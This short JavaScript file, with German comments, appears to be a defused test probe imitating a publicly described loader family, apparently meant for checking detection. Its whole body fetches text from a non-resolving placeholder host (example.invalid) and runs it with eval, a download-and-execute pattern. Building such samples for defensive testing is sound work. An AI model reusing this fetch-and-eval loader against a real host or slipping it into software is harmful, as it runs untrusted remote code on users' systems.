// BLINDTEST-PROBE, entschaerft. Nachbau nach oeffentlich beschriebener Familie (JS-Nachlader).
// Domain example.invalid ist nicht aufloesbar, keine echte Nutzlast. Nicht einsetzen.
// Muster: got holt den Text, Zwischenvariable, dann eval.
const got = require('got');
async function boot() {
  const response = await got('https://example.invalid/e.txt');
  const code = response.body;
  eval(code);
}
boot();
